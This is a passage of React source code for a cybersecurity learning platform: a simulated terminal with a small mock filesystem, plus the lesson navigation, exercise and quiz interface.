    { type: "system", text: "Welcome to the CyberShell Simulator. Type 'help' to see available commands." }
  ]);
  const [input, setInput] = useState("");
  const termRef = useRef(null);

  const filesystem = {
    "/": ["etc", "home", "var", "tmp", "bin", "usr"],
    "/etc": ["passwd", "shadow", "hosts", "ssh", "nginx"],
    "/home": ["joshua"],
    "/home/joshua": [".ssh", "projects", "notes.txt"],
    "/var": ["log", "www"],
    "/var/log": ["auth.log", "syslog", "access.log"],
  };

  const fileContents = {
    "/etc/passwd": "root:x:0:0:root:/root:/bin/bash\njoshua:x:1000:1000:Joshua:/home/joshua:/bin/zsh\nnobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
    "/etc/hosts": "127.0.0.1\tlocalhost\n192.168.1.100\tmyserver.local\n10.0.0.1\trouter.local",
    "/home/joshua/notes.txt": "TODO: Finish OWASP Top 10 review\nStudy nmap flags\nPractice bash scripting\nSet up home lab with VirtualBox",
    "/var/log/auth.log": "Mar 15 09:22:01 server sshd: Accepted publickey for joshua from 192.168.1.5\nMar 15 09:23:15 server sshd: Failed password for root from 10.0.0.99\nMar 15 09:23:17 server sshd: Failed password for root from 10.0.0.99\nMar 15 09:23:19 server sshd: Failed password for admin from 10.0.0.99\nMar 15 09:24:01 server sudo: joshua : TTY=pts/0 ; COMMAND=/bin/apt update",
  };

  const [cwd, setCwd] = useState("/home/joshua");

  useEffect(() => {
    if (termRef.current) termRef.current.scrollTop = termRef.current.scrollHeight;
  }, [history]);

  const processCommand = (cmd) => {
    const parts = cmd.trim().split(/\s+/);
    const command = parts[0];
    const args = parts.slice(1);
    
    switch (command) {
      case "help":
        return "Available commands:\n  ls [dir]     - List directory contents\n  cd <dir>     - Change directory\n  cat <file>   - Read file contents\n  pwd          - Print working directory\n  whoami       - Current user\n  echo <text>  - Print text\n  grep <pattern> <file> - Search in file\n  clear        - Clear terminal\n  history      - Command history\n  uname -a     - System info";
      case "pwd":
        return cwd;
      case "whoami":
        return "joshua";
      case "uname":
        return "Linux cybershell 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux";
      case "echo":
        return args.join(" ").replace(/\$SHELL/g, "/bin/zsh").replace(/\$USER/g, "joshua").replace(/\$HOME/g, "/home/joshua");
      case "ls": {
        const target = args[0] ? (args[0].startsWith("/") ? args[0] : `${cwd}/${args[0]}`.replace(/\/+/g, "/")) : cwd;
        const contents = filesystem[target];
        if (!contents) return `ls: cannot access '${target}': No such file or directory`;
        return contents.join("  ");
      }
      case "cd": {
        if (!args[0] || args[0] === "~") { setCwd("/home/joshua"); return ""; }
        if (args[0] === "..") {
          const parent = cwd.split("/").slice(0, -1).join("/") || "/";
          setCwd(parent);
          return "";
        }
        const target = args[0].startsWith("/") ? args[0] : `${cwd}/${args[0]}`.replace(/\/+/g, "/");
        if (filesystem[target]) { setCwd(target); return ""; }
        return `cd: no such file or directory: ${args[0]}`;
      }
      case "cat": {
        if (!args[0]) return "cat: missing operand";
        const path = args[0].startsWith("/") ? args[0] : `${cwd}/${args[0]}`.replace(/\/+/g, "/");
        return fileContents[path] || `cat: ${args[0]}: No such file or directory`;
      }
      case "grep": {
        if (args.length < 2) return "Usage: grep <pattern> <file>";
        const path = args[1].startsWith("/") ? args[1] : `${cwd}/${args[1]}`.replace(/\/+/g, "/");
        const content = fileContents[path];
        if (!content) return `grep: ${args[1]}: No such file or directory`;
        const matches = content.split("\n").filter(l => l.toLowerCase().includes(args[0].toLowerCase()));
        return matches.length ? matches.join("\n") : `(no matches for '${args[0]}')`;
      }
      case "clear":
        setHistory([]);
        return null;
      case "history":
        return history.filter(h => h.type === "input").map((h, i) => `  ${i + 1}  ${h.text}`).join("\n") || "(empty)";
      case "id":
        return "uid=1000(joshua) gid=1000(joshua) groups=1000(joshua),27(sudo),1001(docker)";
      case "date":
        return new Date().toString();
      case "":
        return "";
      default:
        return `${command}: command not found. Type 'help' for available commands.`;
    }
  };

  const handleSubmit = (e) => {
    e.preventDefault();
    const output = processCommand(input);
    const newHistory = [...history, { type: "input", text: input }];
    if (output !== null && output !== "") newHistory.push({ type: "output", text: output });
    setHistory(newHistory);
    setInput("");
  };

  if (!visible) return null;

  return (
    <div style={{ background: "#0a0a0f", borderRadius: 12, border: "1px solid #1a1a2e", overflow: "hidden" }}>
      <div style={{ background: "#12121f", padding: "8px 16px", display: "flex", gap: 8, alignItems: "center" }}>
        <div style={{ width: 12, height: 12, borderRadius: "50%", background: "#ff5f57" }} />
        <div style={{ width: 12, height: 12, borderRadius: "50%", background: "#febc2e" }} />
        <div style={{ width: 12, height: 12, borderRadius: "50%", background: "#28c840" }} />
        <span style={{ marginLeft: 12, color: "#666", fontSize: 12, fontFamily: "'JetBrains Mono', monospace" }}>cybershell — joshua@simulator</span>
      </div>
      <div ref={termRef} style={{ padding: 16, maxHeight: 350, overflowY: "auto", fontFamily: "'JetBrains Mono', 'Fira Code', monospace", fontSize: 13, lineHeight: 1.6 }}>
        {history.map((entry, i) => (
          <div key={i} style={{ color: entry.type === "input" ? "#00ff88" : entry.type === "system" ? "#bf5af2" : "#c8c8d0", whiteSpace: "pre-wrap", wordBreak: "break-all" }}>
            {entry.type === "input" ? (
              <><span style={{ color: "#ff6b35" }}>joshua</span><span style={{ color: "#555" }}>@</span><span style={{ color: "#bf5af2" }}>cyber</span><span style={{ color: "#555" }}>:</span><span style={{ color: "#3b82f6" }}>{cwd}</span><span style={{ color: "#555" }}>$</span> {entry.text}</>
            ) : entry.text}
          </div>
        ))}
        <form onSubmit={handleSubmit} style={{ display: "flex", alignItems: "center" }}>
          <span style={{ color: "#ff6b35" }}>joshua</span><span style={{ color: "#555" }}>@</span><span style={{ color: "#bf5af2" }}>cyber</span><span style={{ color: "#555" }}>:</span><span style={{ color: "#3b82f6" }}>{cwd}</span><span style={{ color: "#555" }}>$ </span>
          <input
            value={input}
            onChange={e => setInput(e.target.value)}
            style={{ flex: 1, background: "transparent", border: "none", color: "#00ff88", fontFamily: "inherit", fontSize: "inherit", outline: "none", caretColor: "#00ff88" }}
            autoFocus
            spellCheck={false}
          />
        </form>
      </div>
    </div>
  );
};

export default function CyberLearningPlatform() {
  const [activeTrack, setActiveTrack] = useState("terminal");
  const [activeModule, setActiveModule] = useState(0);
  const [activeLesson, setActiveLesson] = useState(0);
  const [showExercise, setShowExercise] = useState(false);
  const [view, setView] = useState("learn");
  const [quizState, setQuizState] = useState({ current: 0, score: 0, answers: [], done: false });
  const [completedLessons, setCompletedLessons] = useState(new Set());
  const [showTerminal, setShowTerminal] = useState(false);

  const track = TRACKS.find(t => t.id === activeTrack);
  const module_ = track.modules[activeModule];
  const lesson = module_?.lessons[activeLesson];
  const quizzes = QUIZ_DATA[activeTrack] || [];
  
  const totalLessons = TRACKS.reduce((acc, t) => acc + t.modules.reduce((a, m) => a + m.lessons.length, 0), 0);
  const progress = Math.round((completedLessons.size / totalLessons) * 100);

  const markComplete = () => {
    const key = `${activeTrack}-${activeModule}-${activeLesson}`;
    setCompletedLessons(prev => new Set([...prev, key]));
  };

  const isCompleted = (t, m, l) => completedLessons.has(`${t}-${m}-${l}`);

  const nextLesson = () => {
    markComplete();
    if (activeLesson < module_.lessons.length - 1) {
      setActiveLesson(activeLesson + 1);
    } else if (activeModule < track.modules.length - 1) {
      setActiveModule(activeModule + 1);
      setActiveLesson(0);
    }
    setShowExercise(false);
  };

  const handleQuizAnswer = (idx) => {
    const correct = idx === quizzes[quizState.current].answer;
    const newAnswers = [...quizState.answers, { selected: idx, correct }];
    const newScore = quizState.score + (correct ? 1 : 0);
    const done = quizState.current >= quizzes.length - 1;
    setQuizState({ current: done ? quizState.current : quizState.current + 1, score: newScore, answers: newAnswers, done });
  };

  const resetQuiz = () => setQuizState({ current: 0, score: 0, answers: [], done: false });

  return (
    <div style={{ minHeight: "100vh", background: "#08080e", color: "#e0e0e8", fontFamily: "'DM Sans', 'Segoe UI', system-ui, sans-serif" }}>
      <link href="https://fonts.googleapis.com/css2?family=DM+Sans:wght@400;500;600;700&family=JetBrains+Mono:wght@400;500&family=Space+Grotesk:wght@700&display=swap" rel="stylesheet" />
      
      {/* Header */}
      <div style={{ background: "linear-gradient(135deg, #0a0a14 0%, #12121f 100%)", borderBottom: "1px solid #1a1a2e", padding: "20px 24px" }}>
        <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center", flexWrap: "wrap", gap: 12 }}>
          <div>
            <h1 style={{ margin: 0, fontSize: 22, fontWeight: 700, letterSpacing: "-0.02em" }}>
              <span style={{ color: "#00ff88" }}>▸</span> CyberPath
            </h1>
            <p style={{ margin: "4px 0 0", fontSize: 13, color: "#666" }}>Terminal · IT · Cybersecurity — built for engineers</p>
          </div>
          <div style={{ display: "flex", alignItems: "center", gap: 16 }}>
            <div style={{ fontSize: 12, color: "#888" }}>
              {completedLessons.size}/{totalLessons} lessons · <span style={{ color: "#00ff88" }}>{progress}%</span>
            </div>
            <div style={{ width: 120, height: 6, background: "#1a1a2e", borderRadius: 3, overflow: "hidden" }}>
              <div style={{ width: `${progress}%`, height: "100%", background: "linear-gradient(90deg, #00ff88, #bf5af2)", borderRadius: 3, transition: "width 0.5s ease" }} />
            </div>
          </div>
        </div>
      </div>

      <div style={{ display: "flex", minHeight: "calc(100vh - 80px)" }}>
        {/* Sidebar */}
        <div style={{ width: 260, minWidth: 260, background: "#0a0a14", borderRight: "1px solid #1a1a2e", overflowY: "auto", display: "flex", flexDirection: "column" }}>
          {/* Track selector */}
          <div style={{ padding: 12, display: "flex", flexDirection: "column", gap: 4 }}>
            {TRACKS.map(t => (
              <button
                key={t.id}
                onClick={() => { setActiveTrack(t.id); setActiveModule(0); setActiveLesson(0); setView("learn"); setShowExercise(false); resetQuiz(); }}
                style={{
                  display: "flex", alignItems: "center", gap: 10, padding: "10px 12px",
                  background: activeTrack === t.id ? `${t.color}12` : "transparent",
                  border: activeTrack === t.id ? `1px solid ${t.color}30` : "1px solid transparent",
                  borderRadius: 8, cursor: "pointer", textAlign: "left", color: activeTrack === t.id ? t.color : "#888",
                  transition: "all 0.2s"
                }}
              >
                <span style={{ fontSize: 18, width: 28, textAlign: "center" }}>{t.icon}</span>
                <div>
                  <div style={{ fontSize: 13, fontWeight: 600 }}>{t.title}</div>
                  <div style={{ fontSize: 11, color: "#555", marginTop: 2 }}>{t.modules.reduce((a, m) => a + m.lessons.length, 0)} lessons</div>
                </div>
              </button>
            ))}
          </div>
          
          <div style={{ height: 1, background: "#1a1a2e", margin: "4px 12px" }} />
          
          {/* Module/lesson tree */}
          <div style={{ padding: 12, flex: 1, overflowY: "auto" }}>
            {track.modules.map((mod, mi) => (
              <div key={mi} style={{ marginBottom: 16 }}>
                <div style={{ fontSize: 11, fontWeight: 600, color: "#555", textTransform: "uppercase", letterSpacing: "0.05em", padding: "4px 8px", marginBottom: 4 }}>
                  {mod.title}
                </div>
                {mod.lessons.map((les, li) => {
                  const completed = isCompleted(activeTrack, mi, li);
                  const active = activeModule === mi && activeLesson === li && view === "learn";
                  return (
                    <button
                      key={li}
                      onClick={() => { setActiveModule(mi); setActiveLesson(li); setView("learn"); setShowExercise(false); }}
                      style={{
                        display: "flex", alignItems: "center", gap: 8, width: "100%", padding: "8px 10px",
                        background: active ? "#1a1a2e" : "transparent",
                        border: "none", borderRadius: 6, cursor: "pointer", textAlign: "left",
                        color: active ? "#fff" : completed ? "#00ff88" : "#777",
                        fontSize: 12, transition: "all 0.15s"
                      }}
                    >
                      <span style={{ fontSize: 10, width: 16, flexShrink: 0 }}>{completed ? "✓" : "○"}</span>
                      <span style={{ lineHeight: 1.3 }}>{les.title}</span>
                    </button>
                  );
                })}
              </div>
            ))}
          </div>

          {/* Bottom actions */}
          <div style={{ padding: 12, borderTop: "1px solid #1a1a2e", display: "flex", flexDirection: "column", gap: 6 }}>
            <button
              onClick={() => { setView("quiz"); resetQuiz(); }}
              style={{
                padding: "10px 12px", background: view === "quiz" ? "#bf5af212" : "transparent",
                border: view === "quiz" ? "1px solid #bf5af230" : "1px solid #1a1a2e",
                borderRadius: 8, color: view === "quiz" ? "#bf5af2" : "#888", cursor: "pointer",
                fontSize: 13, fontWeight: 500, textAlign: "left"
              }}
            >
              ⚡ Quiz: {track.title}
            </button>
            <button
              onClick={() => setShowTerminal(!showTerminal)}
              style={{
                padding: "10px 12px", background: showTerminal ? "#00ff8812" : "transparent",
                border: showTerminal ? "1px solid #00ff8830" : "1px solid #1a1a2e",
                borderRadius: 8, color: showTerminal ? "#00ff88" : "#888", cursor: "pointer",
                fontSize: 13, fontWeight: 500, textAlign: "left"
              }}
            >
              ▸_ Practice Terminal
            </button>
          </div>
        </div>

        {/* Main content */}
        <div style={{ flex: 1, overflowY: "auto", padding: "28px 36px", maxWidth: 800 }}>
          {view === "learn" && lesson && (
            <>
              <div style={{ marginBottom: 8 }}>
                <span style={{ fontSize: 11, color: track.color, fontWeight: 600, textTransform: "uppercase", letterSpacing: "0.06em" }}>
                  {track.title} → {module_.title}
                </span>
              </div>
              <h2 style={{ margin: "0 0 24px", fontSize: 26, fontWeight: 700, letterSpacing: "-0.02em", color: "#fff" }}>
                {lesson.title}
              </h2>
              
              <div style={{ 
                fontSize: 14, lineHeight: 1.8, color: "#b0b0bc",
                whiteSpace: "pre-wrap"
              }}>
                {lesson.content.split(/(`[^`]+`|```[\s\S]*?```|\*\*[^*]+\*\*)/).map((part, i) => {
                  if (part.startsWith("```")) {
                    const code = part.replace(/```\w*\n?/, "").replace(/```$/, "");
                    return (
                      <pre key={i} style={{ background: "#0d0d18", border: "1px solid #1a1a2e", borderRadius: 8, padding: 16, overflow: "auto", fontSize: 12, fontFamily: "'JetBrains Mono', monospace", color: "#c8c8d0", margin: "12px 0" }}>
                        {code}
                      </pre>
                    );
                  }
                  if (part.startsWith("`") && part.endsWith("`")) {
                    return <code key={i} style={{ background: "#1a1a2e", padding: "2px 6px", borderRadius: 4, fontSize: 12, fontFamily: "'JetBrains Mono', monospace", color: "#00ff88" }}>{part.slice(1, -1)}</code>;
                  }
                  if (part.startsWith("**") && part.endsWith("**")) {
                    return <strong key={i} style={{ color: "#e8e8f0", fontWeight: 600 }}>{part.slice(2, -2)}</strong>;
                  }
                  return <span key={i}>{part}</span>;
                })}
              </div>

              {/* Exercise section */}
              <div style={{ marginTop: 32 }}>
                <button
                  onClick={() => setShowExercise(!showExercise)}
                  style={{
                    display: "flex", alignItems: "center", gap: 8, padding: "12px 20px",
                    background: showExercise ? `${track.color}12` : "#12121f",
                    border: `1px solid ${showExercise ? track.color + "40" : "#1a1a2e"}`,
                    borderRadius: 10, cursor: "pointer", color: showExercise ? track.color : "#aaa",
                    fontSize: 14, fontWeight: 500, transition: "all 0.2s"
                  }}
                >
                  🧪 {showExercise ? "Hide" : "Show"} Hands-On Exercise
                </button>
                
                {showExercise && (
                  <div style={{ marginTop: 16, padding: 20, background: "#0d0d18", border: `1px solid ${track.color}25`, borderRadius: 10, fontSize: 14, lineHeight: 1.7, color: "#b0b0bc" }}>
                    {lesson.exercise.split(/(`[^`]+`)/).map((part, i) => {
                      if (part.startsWith("`") && part.endsWith("`")) {
                        return <code key={i} style={{ background: "#1a1a2e", padding: "2px 6px", borderRadius: 4, fontSize: 12, fontFamily: "'JetBrains Mono', monospace", color: "#ff6b35" }}>{part.slice(1, -1)}</code>;
                      }
                      return <span key={i}>{part}</span>;
                    })}
                  </div>
                )}
              </div>

              {/* Navigation */}
              <div style={{ marginTop: 32, display: "flex", justifyContent: "space-between", alignItems: "center" }}>
                <button
                  onClick={() => {
                    if (activeLesson > 0) { setActiveLesson(activeLesson - 1); setShowExercise(false); }
                    else if (activeModule > 0) { setActiveModule(activeModule - 1); setActiveLesson(track.modules[activeModule - 1].lessons.length - 1); setShowExercise(false); }
                  }}
                  disabled={activeModule === 0 && activeLesson === 0}
                  style={{
                    padding: "10px 20px", background: "#12121f", border: "1px solid #1a1a2e",
                    borderRadius: 8, color: (activeModule === 0 && activeLesson === 0) ? "#333" : "#888",
                    cursor: (activeModule === 0 && activeLesson === 0) ? "default" : "pointer",
                    fontSize: 13
                  }}
                >
                  ← Previous
                </button>
                <button
                  onClick={nextLesson}
                  style={{
                    padding: "10px 24px", background: track.color, border: "none",
                    borderRadius: 8, color: "#000", cursor: "pointer", fontSize: 13,
                    fontWeight: 600, transition: "opacity 0.2s"
                  }}
                >
                  {isCompleted(activeTrack, activeModule, activeLesson) ? "Next →" : "Complete & Next →"}
                </button>
              </div>

              {/* Terminal */}
              {showTerminal && (
                <div style={{ marginTop: 32 }}>
                  <TerminalSim visible={true} />
                </div>
              )}
            </>
          )}

          {view === "quiz" && (
            <div>
              <h2 style={{ margin: "0 0 8px", fontSize: 26, fontWeight: 700, color: "#fff" }}>
                {track.title} Quiz
              </h2>
              <p style={{ color: "#666", fontSize: 14, marginBottom: 28 }}>Test your knowledge — {quizzes.length} questions</p>

              {!quizState.done ? (
                <div>
                  <div style={{ fontSize: 12, color: "#555", marginBottom: 12 }}>
                    Question {quizState.current + 1} of {quizzes.length}
                  </div>
                  <div style={{ width: "100%", height: 4, background: "#1a1a2e", borderRadius: 2, marginBottom: 24 }}>
                    <div style={{ width: `${((quizState.current) / quizzes.length) * 100}%`, height: "100%", background: track.color, borderRadius: 2, transition: "width 0.3s" }} />
                  </div>
                  <h3 style={{ fontSize: 18, fontWeight: 600, color: "#e8e8f0", marginBottom: 20, lineHeight: 1.4 }}>
                    {quizzes[quizState.current].q}
                  </h3>
                  <div style={{ display: "flex", flexDirection: "column", gap: 10 }}>
                    {quizzes[quizState.current].options.map((opt, i) => (
                      <button
                        key={i}
                        onClick={() => handleQuizAnswer(i)}
                        style={{
                          padding: "14px 18px", background: "#12121f", border: "1px solid #1a1a2e",
                          borderRadius: 10, color: "#c8c8d0", cursor: "pointer", textAlign: "left",
                          fontSize: 14, transition: "all 0.15s", lineHeight: 1.4
                        }}
                        onMouseEnter={e => { e.target.style.borderColor = track.color + "60"; e.target.style.background = track.color + "08"; }}
                        onMouseLeave={e => { e.target.style.borderColor = "#1a1a2e"; e.target.style.background = "#12121f"; }}
                      >
                        <span style={{ color: "#555", marginRight: 10, fontFamily: "'JetBrains Mono', monospace", fontSize: 12 }}>
                          {String.fromCharCode(65 + i)}
                        </span>
                        {opt}
                      </button>
                    ))}
                  </div>
                </div>
              ) : (
                <div style={{ textAlign: "center", padding: "40px 0" }}>
                  <div style={{ fontSize: 56, marginBottom: 16 }}>{quizState.score >= quizzes.length * 0.8 ? "🏆" : quizState.score >= quizzes.length * 0.5 ? "📚" : "💪"}</div>
                  <h3 style={{ fontSize: 24, fontWeight: 700, color: "#fff", marginBottom: 8 }}>
                    {quizState.score}/{quizzes.length} Correct
                  </h3>
                  <p style={{ color: "#888", fontSize: 14, marginBottom: 24 }}>
                    {quizState.score >= quizzes.length * 0.8 ? "Excellent work! You're retaining this material." : quizState.score >= quizzes.length * 0.5 ? "Good foundation. Review the lessons you missed." : "Keep studying — review the material and try again."}
                  </p>
                  <div style={{ display: "flex", flexDirection: "column", gap: 8, maxWidth: 500, margin: "0 auto", textAlign: "left" }}>
                    {quizState.answers.map((a, i) => (
                      <div key={i} style={{ display: "flex", alignItems: "center", gap: 10, padding: "10px 14px", background: "#12121f", borderRadius: 8, border: `1px solid ${a.correct ? "#00ff8830" : "#ff4a4a30"}` }}>
                        <span style={{ color: a.correct ? "#00ff88" : "#ff4a4a", fontSize: 14 }}>{a.correct ? "✓" : "✗"}</span>
                        <span style={{ fontSize: 13, color: "#aaa", flex: 1 }}>{quizzes[i].q}</span>
                      </div>
                    ))}
                  </div>
                  <button
                    onClick={resetQuiz}
                    style={{ marginTop: 24, padding: "12px 28px", background: track.color, border: "none", borderRadius: 8, color: "#000", cursor: "pointer", fontSize: 14, fontWeight: 600 }}
                  >
                    Try Again
                  </button>
                </div>
              )}
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
